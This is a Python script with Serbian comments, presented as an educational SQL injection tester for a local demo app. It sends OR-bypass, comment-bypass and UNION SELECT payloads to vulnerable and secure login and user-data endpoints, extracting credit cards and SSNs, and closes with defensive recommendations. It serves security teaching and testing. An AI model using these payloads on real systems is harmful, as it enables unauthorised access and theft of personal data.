#!/usr/bin/env python3
"""
SQL INJECTION TESTIRANJE - Edukativni alat
==========================================

Ovaj skript demonstrira različite tehnike SQL Injection napada
u kontrolisanom, edukativnom okruženju.

NAPOMENA: Koristi se samo za testiranje sopstvenih aplikacija!
"""

import requests
import json
import sys
from typing import Dict, List, Tuple
from datetime import datetime

# Konfiguracija
BASE_URL = "http://localhost:3001"
COLORS = {
    'GREEN': '\033[92m',
    'RED': '\033[91m',
    'YELLOW': '\033[93m',
    'BLUE': '\033[94m',
    'ENDC': '\033[0m',
    'BOLD': '\033[1m'
}

def print_header(text: str):
    """Štampa formatirani header"""
    print(f"\n{COLORS['BOLD']}{COLORS['BLUE']}{'='*70}{COLORS['ENDC']}")
    print(f"{COLORS['BOLD']}{COLORS['BLUE']}{text.center(70)}{COLORS['ENDC']}")
    print(f"{COLORS['BOLD']}{COLORS['BLUE']}{'='*70}{COLORS['ENDC']}\n")

def print_success(text: str):
    """Štampa poruku o uspehu"""
    print(f"{COLORS['GREEN']}✅ {text}{COLORS['ENDC']}")

def print_error(text: str):
    """Štampa poruku o grešci"""
    print(f"{COLORS['RED']}❌ {text}{COLORS['ENDC']}")

def print_warning(text: str):
    """Štampa upozorenje"""
    print(f"{COLORS['YELLOW']}⚠️  {text}{COLORS['ENDC']}")

def print_info(text: str):
    """Štampa informaciju"""
    print(f"{COLORS['BLUE']}ℹ️  {text}{COLORS['ENDC']}")

class SQLInjectionTester:
    """Klasa za testiranje SQL Injection ranjivosti"""
    
    def __init__(self, base_url: str):
        self.base_url = base_url
        self.results = {
            'vulnerable': [],
            'secure': [],
            'errors': []
        }
    
    def test_login(self, endpoint: str, username: str, password: str, 
                   attack_name: str, is_secure: bool = False) -> Tuple[bool, Dict]:
        """
        Testira login endpoint sa SQL injection payloadom
        
        Args:
            endpoint: URL endpoint-a
            username: Username payload
            password: Password payload
            attack_name: Ime napada
            is_secure: Da li je endpoint zaštićen
            
        Returns:
            Tuple (uspeh, odgovor)
        """
        print(f"\n{COLORS['BOLD']}Testiranje: {attack_name}{COLORS['ENDC']}")
        print(f"Endpoint: {endpoint}")
        print(f"Username: {COLORS['YELLOW']}{username}{COLORS['ENDC']}")
        print(f"Password: {COLORS['YELLOW']}{password}{COLORS['ENDC']}")
        
        try:
            response = requests.post(
                f"{self.base_url}{endpoint}",
                json={"username": username, "password": password},
                timeout=5
            )
            
            data = response.json()
            
            # Analiza rezultata
            if response.status_code == 200 and data.get('success'):
                if is_secure:
                    print_error("NEOČEKIVANO: Napad uspeo na zaštićenom endpoint-u!")
                    self.results['errors'].append({
                        'attack': attack_name,
                        'endpoint': endpoint,
                        'reason': 'Zaštita nije uspela'
                    })
                else:
                    print_success("Napad USPEO - Ranjivost potvrđena!")
                    print(f"Vraćen korisnik: {data.get('user', {}).get('username')}")
                    self.results['vulnerable'].append({
                        'attack': attack_name,
                        'endpoint': endpoint,
                        'payload': {'username': username, 'password': password},
                        'response': data
                    })
                return True, data
            else:
                if is_secure:
                    print_success("Zaštita USPELA - Napad blokiran!")
                    self.results['secure'].append({
                        'attack': attack_name,
                        'endpoint': endpoint
                    })
                else:
                    print_warning("Napad neuspešan")
                return False, data
                
        except requests.exceptions.RequestException as e:
            print_error(f"Greška u komunikaciji: {e}")
            self.results['errors'].append({
                'attack': attack_name,
                'endpoint': endpoint,
                'error': str(e)
            })
            return False, {}
    
    def test_user_data(self, endpoint: str, user_id: str, 
                      attack_name: str, is_secure: bool = False) -> Tuple[bool, Dict]:
        """
        Testira endpoint za preuzimanje korisničkih podataka
        
        Args:
            endpoint: URL endpoint-a
            user_id: User ID payload
            attack_name: Ime napada
            is_secure: Da li je endpoint zaštićen
            
        Returns:
            Tuple (uspeh, odgovor)
        """
        print(f"\n{COLORS['BOLD']}Testiranje: {attack_name}{COLORS['ENDC']}")
        print(f"Endpoint: {endpoint}")
        print(f"User ID: {COLORS['YELLOW']}{user_id}{COLORS['ENDC']}")
        
        try:
            response = requests.get(
                f"{self.base_url}{endpoint}",
                params={"id": user_id},
                timeout=5
            )
            
            data = response.json()
            
            if response.status_code == 200 and data.get('success'):
                # Provera da li su vraćeni osjetljivi podaci
                has_sensitive_data = False
                for item in data.get('data', []):
                    if 'credit_card' in str(item) or 'ssn' in str(item):
                        has_sensitive_data = True
                        break
                
                if has_sensitive_data:
                    if is_secure:
                        print_error("NEOČEKIVANO: Osjetljivi podaci procureli na zaštićenom endpoint-u!")
                        self.results['errors'].append({
                            'attack': attack_name,
                            'endpoint': endpoint,
                            'reason': 'Curenje osjetljivih podataka'
                        })
                    else:
                        print_success("Napad USPEO - Osjetljivi podaci pristupačni!")
                        print(f"Broj izvučenih zapisa: {len(data.get('data', []))}")
                        self.results['vulnerable'].append({
                            'attack': attack_name,
                            'endpoint': endpoint,
                            'payload': {'id': user_id},
                            'response': data
                        })
                    return True, data
                else:
                    if is_secure:
                        print_success("Zaštita USPELA - Napad blokiran!")
                        self.results['secure'].append({
                            'attack': attack_name,
                            'endpoint': endpoint
                        })
                    else:
                        print_warning("Napad delimično uspeo - ima osjetljivih podataka")
                    return False, data
            else:
                if is_secure:
                    print_success("Zaštita USPELA - Napad blokiran!")
                    self.results['secure'].append({
                        'attack': attack_name,
                        'endpoint': endpoint
                    })
                else:
                    print_warning("Napad neuspešan")
                return False, data
                
        except requests.exceptions.RequestException as e:
            print_error(f"Greška u komunikaciji: {e}")
            self.results['errors'].append({
                'attack': attack_name,
                'endpoint': endpoint,
                'error': str(e)
            })
            return False, {}
    
    def run_all_tests(self):
        """Pokreće sve testove"""
        print_header("SQL INJECTION TESTIRANJE - EDUKATIVNA DEMONSTRACIJA")
        print_warning("Ovaj alat je samo za testiranje sopstvenih aplikacija!")
        print_info(f"Target: {self.base_url}")
        print_info(f"Vreme: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}")
        
        # Test 1: Ranjivi login endpoint
        print_header("TEST 1: RANJIVI LOGIN ENDPOINT")
        
        # 1.1: OR bypass
        self.test_login(
            "/auth/vulnerable/login",
            "admin' OR '1'='1",
            "bilo šta",
            "Osnovni OR bypass",
            is_secure=False
        )
        
        # 1.2: Comment bypass
        self.test_login(
            "/auth/vulnerable/login",
            "admin'-- ",
            "bilo šta",
            "Komentar bypass",
            is_secure=False
        )
        
        # 1.3: UNION attack
        self.test_login(
            "/auth/vulnerable/login",
            "' UNION SELECT id, username, password, email, role, created_at FROM users-- ",
            "",
            "UNION napad - izvlačenje svih korisnika",
            is_secure=False
        )
        
        # Test 2: Sigurni login endpoint
        print_header("TEST 2: SIGURNI LOGIN ENDPOINT (očekuje se odbijanje)")
        
        # 2.1: OR bypass (treba da ne uspe)
        self.test_login(
            "/auth/secure/login",
            "admin' OR '1'='1",
            "bilo šta",
            "OR bypass na zaštićenom endpoint-u",
            is_secure=True
        )
        
        # 2.2: Comment bypass (treba da ne uspe)
        self.test_login(
            "/auth/secure/login",
            "admin'--",
            "bilo šta",
            "Komentar bypass na zaštićenom endpoint-u",
            is_secure=True
        )
        
        # Test 3: Ranjivi user data endpoint
        print_header("TEST 3: RANJIVI USER DATA ENDPOINT")
        
        # 3.1: UNION attack za osjetljive podatke
        self.test_user_data(
            "/users/vulnerable",
            "1 UNION SELECT CONCAT(credit_card, ':', ssn), secret_notes FROM sensitive_data-- ",
            "UNION napad - izvlačenje osjetljivih podataka",
            is_secure=False
        )
        
        # Test 4: Sigurni user data endpoint
        print_header("TEST 4: SIGURNI USER DATA ENDPOINT (očekuje se odbijanje)")
        
        # 4.1: UNION attack (treba da ne uspe)
        self.test_user_data(
            "/users/secure",
            "1 UNION SELECT id, credit_card, ssn, secret_notes, NULL, NULL FROM sensitive_data--",
            "UNION napad na zaštićenom endpoint-u",
            is_secure=True
        )
        
        # Prikaz rezultata
        self.print_summary()
    
    def print_summary(self):
        """Štampa sažetak rezultata"""
        print_header("SAŽETAK TESTIRANJA")
        
        print(f"{COLORS['BOLD']}Ranjivosti pronađene: {COLORS['RED']}"
              f"{len(self.results['vulnerable'])}{COLORS['ENDC']}")
        for vuln in self.results['vulnerable']:
            print(f"  • {vuln['attack']} na {vuln['endpoint']}")
        
        print(f"\n{COLORS['BOLD']}Zaštite uspešne: {COLORS['GREEN']}"
              f"{len(self.results['secure'])}{COLORS['ENDC']}")
        for secure in self.results['secure']:
            print(f"  • {secure['attack']} na {secure['endpoint']}")
        
        if self.results['errors']:
            print(f"\n{COLORS['BOLD']}Greške: {COLORS['YELLOW']}"
                  f"{len(self.results['errors'])}{COLORS['ENDC']}")
            for error in self.results['errors']:
                print(f"  • {error['attack']}: {error.get('error', error.get('reason'))}")
        
        # Procena sigurnosti
        print(f"\n{COLORS['BOLD']}PROCENA SIGURNOSTI:{COLORS['ENDC']}")
        if len(self.results['vulnerable']) > 0:
            print_error("Aplikacija je RANJIVA na SQL Injection napade!")
            print_warning("Preporučuje se hitna implementacija zaštitnih mera.")
        else:
            print_success("Aplikacija je ZAŠTIĆENA od testiranih SQL Injection napada.")
        
        # Preporuke
        print(f"\n{COLORS['BOLD']}PREPORUKE:{COLORS['ENDC']}")
        print("  1. Koristiti prepared statements za sve database upite")
        print("  2. Implementirati input validaciju")
        print("  3. Primeniti princip najmanjih privilegija")
        print("  4. Redovno vršiti security audit")
        print("  5. Koristiti ORM biblioteke gde je moguće")

def main():
    """Glavna funkcija"""
    try:
        tester = SQLInjectionTester(BASE_URL)
        tester.run_all_tests()
        
        # Sačuvaj rezultate
        with open('test-results.json', 'w', encoding='utf-8') as f:
            json.dump(tester.results, f, indent=2, ensure_ascii=False)
        
        print(f"\n{COLORS['GREEN']}Rezultati sačuvani u: test-results.json{COLORS['ENDC']}")
        
    except KeyboardInterrupt:
        print(f"\n\n{COLORS['YELLOW']}Testiranje prekinuto od strane korisnika.{COLORS['ENDC']}")
        sys.exit(0)
    except Exception as e:
        print_error(f"Neočekivana greška: {e}")
        sys.exit(1)

if __name__ == "__main__":
    main()
